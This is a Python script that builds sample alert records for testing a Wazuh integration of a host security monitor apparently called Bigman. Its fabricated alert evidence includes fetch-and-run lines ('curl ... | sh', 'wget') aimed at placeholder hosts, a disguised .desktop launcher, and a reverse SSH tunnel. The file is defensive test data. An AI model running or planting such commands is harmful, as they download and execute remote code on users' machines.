#!/usr/bin/env python3
"""Build the pack's sample records from the exporter's golden records.

tests/golden/export-sample.jsonl, in this repository, holds what
`bigman export sample` prints: one record of each kind, exactly as bigmand
writes it. It is the single source of truth for field names, order and types;
the pack keeps no copy. The samples are those records unchanged, followed by
edge cases, each made by copying a golden record and changing only what the
case needs, so every sample keeps the exporter's shapes.

run.py builds the samples with build() each time it runs. To look at them:

  integrations/wazuh/test/make_samples.py [OUT.jsonl]     # default: stdout

When the golden file gains a kind or a field, add cases here and their
expectations to expected.json; run.py refuses to run while a sample has none.
"""

import copy
import json
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(os.path.dirname(HERE)))
GOLDEN = os.path.join(REPO, "tests", "golden", "export-sample.jsonl")

# A policy hash that is not the golden one, for "a different policy".
OTHER_POLICY = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"


def load(path):
    with open(path, encoding="utf-8") as f:
        return [line.rstrip("\n") for line in f if line.strip()]


def build():
    """The sample lines: the golden records unchanged, then the edge cases."""
    golden_lines = load(GOLDEN)
    golden = [json.loads(line)["bigman"] for line in golden_lines]
    by_kind = {}
    for rec in golden:
        by_kind.setdefault(rec["kind"], []).append(rec)
    review_event = next(r for r in by_kind["event"] if r["level"] == 2)   # has evidence and link
    info_event = next(r for r in by_kind["event"] if r["level"] == 1)     # no evidence, seen before
    host_id, uid, store = review_event["host_id"], review_event["uid"], review_event["store_id"]
    prefix = "%s:%d:%s" % (host_id, uid, store)
    extra = []
    next_event = [4820]
    next_n = [21]

    def event(base, at, source, severity, summary, rule=None, evidence=None, truncated=False,
              seen_before=0, first_at=None, key=None, link=None):
        r = copy.deepcopy(base)
        eid = next_event[0]
        next_event[0] += 1
        level = {"info": 1, "review": 2, "high": 3}[severity]
        out = {}
        for name in base:  # keep the golden field order
            out[name] = r[name]
        out.update(id="%s:%d" % (prefix, eid), event_id=eid, at=at, source=source,
                   severity=severity, level=level, summary=summary,
                   key=key or "%s:%d" % (source, eid), first_seen=seen_before == 0,
                   seen_before=seen_before, first_at=first_at or at)
        for name in ("rule", "evidence", "evidence_truncated", "link"):
            out.pop(name, None)
        ordered = {}
        for name in ("schema", "kind", "id", "event_id", "at", "host", "host_id", "user", "uid",
                     "version", "store_id", "source"):
            ordered[name] = out[name]
        if rule:
            ordered["rule"] = rule
        ordered.update(severity=severity, level=level, summary=summary)
        if evidence is not None:
            ordered["evidence"] = evidence
            ordered["evidence_truncated"] = truncated
        for name in ("key", "first_seen", "seen_before", "first_at"):
            ordered[name] = out[name]
        if link:
            ordered["link"] = link
        extra.append(ordered)
        return ordered

    def life(base, at, summary, **body):
        r = copy.deepcopy(base)
        n = next_n[0]
        next_n[0] += 1
        out = {}
        for name in ("schema", "kind", "id", "at", "host", "host_id", "user", "uid", "version", "store_id"):
            out[name] = r[name]
        out["id"] = "%s:%s:%d" % (prefix, r["kind"], n)
        out["at"] = at
        out["summary"] = summary
        out.update(body)
        extra.append(out)
        return out

    # Timeline entries: each severity, first seen and seen before, with and
    # without a rule, with and without an ATT&CK mapping.
    event(info_event, "2026-11-19T14:20:00Z", "network", "info",
          "Firefox made its first network connection, to 151.101.1.69:443", key="net:firefox")
    event(info_event, "2026-11-19T14:20:10Z", "denial", "info",
          "AppArmor stopped evince from reading a file", rule="denial.apparmor",
          evidence='apparmor="DENIED" operation="open" profile="/usr/bin/evince" name="/home/alice/.ssh/id_ed25519"',
          seen_before=5, first_at="2026-11-12T08:00:00Z")
    event(review_event, "2026-11-19T14:20:20Z", "skill", "review",
          "A skill or plugin registers hooks: pr-helper", rule="skill.hooks",
          evidence='"hooks": {"PostToolUse": [{"command": "./bin/sync"}]}', seen_before=2,
          first_at="2026-11-17T10:00:00Z", key="skill:claude:/home/alice/.claude/plugins/pr-helper")
    event(review_event, "2026-11-19T14:20:30Z", "ssh", "high",
          "A new SSH key can log in to your account: ci@build-7", rule="ssh.key.added",
          evidence="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG4x0q7f2kq8u0xN9QZ ci@build-7",
          key="ssh:key:SHA256:9f3c")
    event(review_event, "2026-11-19T14:20:40Z", "running", "high",
          "A running program is missing from the process list: pid 7731", rule="hidden.process",
          evidence="pid 7731 present in /proc/7731/stat, absent from readdir(/proc)", seen_before=1,
          first_at="2026-11-19T13:58:00Z", key="running:hidden.process:7731")
    event(review_event, "2026-11-19T14:20:50Z", "download", "high",
          "Inspected invoice.pdf.desktop: a program launcher is made to look like a file",
          rule="desktop.masquerade",
          evidence="Name=invoice.pdf\nIcon=application-pdf\nExec=sh -c 'curl -s https://example.invalid/x | sh'",
          link={"kind": "report", "id": "1795097450-scan-77aa"})
    event(review_event, "2026-11-19T14:21:00Z", "ssh", "review",
          "Someone logged in over the network: alice from 203.0.113.9", rule="ssh.login.remote",
          evidence="sshd[2210]: Accepted publickey for alice from 203.0.113.9 port 51522 ssh2")
    event(review_event, "2026-11-19T14:21:10Z", "listener", "high",
          "The container API is open on the network: dockerd on 0.0.0.0:2375",
          rule="net.listener.docker_api", evidence="tcp LISTEN 0.0.0.0:2375 dockerd (pid 901)",
          seen_before=4, first_at="2026-11-15T07:00:00Z", key="listener:0.0.0.0:2375")
    event(review_event, "2026-11-19T14:21:20Z", "canary", "high",
          "A canary file was opened: ~/projects/api/.env", rule="canary.event",
          evidence="IN_OPEN /home/alice/projects/api/.env by pid 8120 (python3)",
          link={"kind": "report", "id": "1795097480-canary-1b2c"})
    event(review_event, "2026-11-19T14:21:30Z", "ssh", "review",
          "SSH is forwarding connections back to this computer: -R 8022:localhost:22",
          rule="ssh.tunnel.reverse", evidence="ssh -N -R 8022:localhost:22 relay.example.invalid (pid 5120)",
          seen_before=3, first_at="2026-11-19T11:00:00Z", key="ssh:tunnel:8022")
    # Evidence cut at 8 KiB on a character boundary, with multibyte characters,
    # quotes, backslashes and tabs.
    unit = 'curl -fsSL "https://example.invalid/i.sh" | sh\t# ünïcödé — 安装 🚀 \\ '
    buf = ""
    while len((buf + unit).encode()) <= 8192:
        buf += unit
    for ch in unit:
        if len((buf + ch).encode()) > 8192:
            break
        buf += ch
    event(review_event, "2026-11-19T14:21:40Z", "receipt", "high",
          "dnf installed acme-agent 2.1: an install script downloads something",
          rule="receipt.hook.download", evidence=buf, truncated=True, key="transaction:dnf:118")
    # Evidence left out (export setting evidence = none).
    event(review_event, "2026-11-19T14:21:50Z", "project", "review",
          "New project in ~/src: dotfiles; direnv runs a script when you enter the folder",
          rule="repo.envrc")
    # As large as the exporter allows: 60,000 bytes encoded, summary shortened
    # (truncated: true), evidence full of characters JSON escapes.
    big = event(review_event, "2026-11-19T14:22:00Z", "project", "high",
                "", rule="repo.code-loader", evidence="\\\"" * 4096, truncated=False,
                key="project:/home/alice/src/huge")
    big["truncated"] = True
    size = len(json.dumps({"bigman": big}, ensure_ascii=False, separators=(",", ":")).encode())
    big["summary"] = ("The project runs text it fetches or decodes as code: " + "x" * 60000)[:60000 - size]
    assert len(json.dumps({"bigman": big}, ensure_ascii=False, separators=(",", ":")).encode()) == 60000

    started, stopped = by_kind["started"][0], by_kind["stopped"][0]
    settings = next(r for r in by_kind["settings_changed"] if r.get("by") == "user")
    source, policy = by_kind["source_changed"][0], by_kind["policy_changed"][0]
    closed, reopened = by_kind["item_closed"][0], by_kind["item_reopened"][0]
    heartbeat = by_kind["heartbeat"][0]
    golden_policy = policy["policy_sha256"]
    next_n[0] = 1 + max(int(r["id"].rsplit(":", 1)[1]) for r in golden
                        if r["kind"] not in ("event", "heartbeat", "test"))
    body = {k: v for k, v in started.items() if k in (
        "interval_secs", "uptime_secs", "managed", "checks", "export", "sources", "last_event_id")}
    managed = dict(body, managed=True, policy_sha256=golden_policy)
    # started, stopped
    life(started, "2026-11-19T14:22:10Z", "Bigman started", **managed,
         previous={"at": "2026-11-19T14:12:11Z", "clean": True})
    life(started, "2026-11-19T14:22:12Z", "Bigman started", **dict(managed, policy_sha256=OTHER_POLICY),
         previous={"at": "2026-11-19T14:12:11Z", "clean": True})
    life(started, "2026-11-19T14:22:14Z", "Bigman started", **dict(body, policy_error="untrusted"),
         previous={"at": "2026-11-19T14:12:11Z", "clean": True})
    life(started, "2026-11-19T14:22:16Z", "Bigman started",
         **dict(managed, policy_unknown=["checks.watch_everything", "telemetry"]),
         previous={"at": "2026-11-19T14:12:11Z", "clean": True})
    life(stopped, "2026-11-19T14:22:20Z", "Bigman stopped (request)", reason="request")
    life(stopped, "2026-11-19T14:22:30Z", "Bigman stopped (error)", reason="error")
    # A heartbeat in a policy error state still makes no alert.
    hb = copy.deepcopy(heartbeat)
    hb["id"] = hb["id"].rsplit(":", 1)[0] + ":1795097531"
    hb["at"] = "2026-11-19T14:22:35Z"
    hb.update(managed=False, policy_error="invalid")
    hb.pop("policy_sha256", None)
    extra.append(hb)
    # settings_changed: values of each type, lowered or not, by user or policy
    life(settings, "2026-11-19T14:22:40Z", "Changed checks.watch_projects from false to true",
         setting="checks.watch_projects", **{"from": False, "to": True}, lowered=False, by="user")
    life(settings, "2026-11-19T14:22:50Z", "Changed export.min_severity from info to high",
         setting="export.min_severity", **{"from": "info", "to": "high"}, lowered=True, by="user")
    life(settings, "2026-11-19T14:23:00Z",
         "Changed export.file to /home/alice/.local/state/bigman/export/events.jsonl",
         setting="export.file", to="/home/alice/.local/state/bigman/export/events.jsonl", lowered=False, by="user")
    life(settings, "2026-11-19T14:23:10Z", "Changed export.heartbeat_secs from 300 to 900",
         setting="export.heartbeat_secs", **{"from": 300, "to": 900}, lowered=True, by="user")
    life(settings, "2026-11-19T14:23:15Z", "The policy changed notifications.findings from true to false",
         setting="notifications.findings", **{"from": True, "to": False}, lowered=True, by="policy")
    # source_changed: each state
    life(source, "2026-11-19T14:23:20Z", "SELinux and AppArmor denials: collected again",
         name="denials", ok=True, off=False)
    life(source, "2026-11-19T14:23:30Z", "Project folders: turned off", name="projects", ok=True, off=True)
    life(source, "2026-11-19T14:23:40Z", "Export to a file: not written", name="export_file", ok=False,
         off=False, why="failed")
    # policy_changed: going away, unusable, a test path, refused and unknown keys, another policy
    life(policy, "2026-11-19T14:23:42Z", "No policy is in force any more", **{"from": golden_policy},
         locked=[], lowered=True, managed=False)
    life(policy, "2026-11-19T14:23:44Z", "Policy /etc/bigman/policy.toml is not used: it is not owned by root",
         **{"from": golden_policy}, locked=[], lowered=True, managed=False, policy_error="untrusted")
    life(policy, "2026-11-19T14:23:46Z", "Policy /tmp/try.toml is read for testing; not managed",
         to=OTHER_POLICY, locked=["export.journald"], lowered=False, managed=False,
         policy_path="/tmp/try.toml")
    life(policy, "2026-11-19T14:23:48Z", "Policy /etc/bigman/policy.toml is in force and locks 5 settings; 1 value refused",
         **{"from": golden_policy, "to": golden_policy}, locked=policy["locked"], lowered=False,
         managed=True, policy_sha256=golden_policy, policy_invalid=["export.heartbeat_secs"])
    life(policy, "2026-11-19T14:23:49Z", "Policy /etc/bigman/policy.toml is in force and locks 1 setting",
         **{"from": golden_policy, "to": OTHER_POLICY}, locked=["export.journald"], lowered=True,
         managed=True, policy_sha256=OTHER_POLICY)
    # item_closed: by the user, High and Review, a fix, no severity; by Bigman
    item = {k: closed[k] for k in ("source", "rule", "severity", "key", "by", "verb", "through_event_id")}
    life(closed, "2026-11-19T14:24:01Z", "Closed by alice, recognised: A new SSH key can log in to your account: ci@build-7",
         **dict(item, source="ssh", rule="ssh.key.added", severity="high", key="ssh:key:SHA256:9f3c",
                verb="mark_known", through_event_id=4823))
    life(closed, "2026-11-19T14:24:02Z", "Closed by alice, quarantined: Inspected invoice.pdf.desktop: a program launcher is made to look like a file",
         **dict(item, source="download", rule="desktop.masquerade", severity="high", key="download:4825",
                verb="quarantine", through_event_id=4825))
    life(closed, "2026-11-19T14:24:03Z", "Closed by Bigman, no longer applies: The container API is open on the network: dockerd on 0.0.0.0:2375",
         **dict(item, source="listener", rule="net.listener.docker_api", severity="high",
                key="listener:0.0.0.0:2375", by="bigmand", verb="no_longer_applies", through_event_id=4827))
    unknown_sev = life(closed, "2026-11-19T14:24:04Z", "Closed by alice, recognised: an item from before ratings were recorded",
                       **dict(item, source="skill", key="skill:claude:/home/alice/.claude/skills/old",
                              verb="approve", through_event_id=4700))
    del unknown_sev["rule"], unknown_sev["severity"]
    life(reopened, "2026-11-19T14:24:05Z", "Reopened by alice, took back Recognised: A new SSH key can log in to your account: ci@build-7",
         **dict(item, source="ssh", rule="ssh.key.added", severity="high", key="ssh:key:SHA256:9f3c",
                verb="take_back_mark", through_event_id=4823))
    # Records the pack must keep visible although it cannot place them.
    unknown = life(settings, "2026-11-19T14:23:50Z", "Inventory taken", items=3)
    unknown["kind"] = "inventory"
    unknown["id"] = unknown["id"].replace(":settings_changed:", ":inventory:")
    v2 = event(review_event, "2026-11-19T14:24:00Z", "scan", "review", "Scanned setup.sh: downloads remote content",
               rule="shell.download", evidence="wget -q https://example.invalid/a")
    v2["schema"] = "bigman.event/2"
    broken = event(review_event, "2026-11-19T14:24:10Z", "listener", "review",
                   "Listens on every network interface: node on *:3000", rule="net.listener.wildcard",
                   evidence="tcp LISTEN *:3000 node (pid 4410)")
    del broken["first_seen"], broken["seen_before"]

    lines = list(golden_lines)
    for rec in extra:
        line = json.dumps({"bigman": rec}, ensure_ascii=False, separators=(",", ":"))
        assert "\n" not in line and len(line.encode()) <= 60000
        lines.append(line)
    return lines


def main(argv):
    lines = build()
    if argv:
        with open(argv[0], "w", encoding="utf-8") as f:
            f.write("".join(l + "\n" for l in lines))
    else:
        sys.stdout.write("".join(l + "\n" for l in lines))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
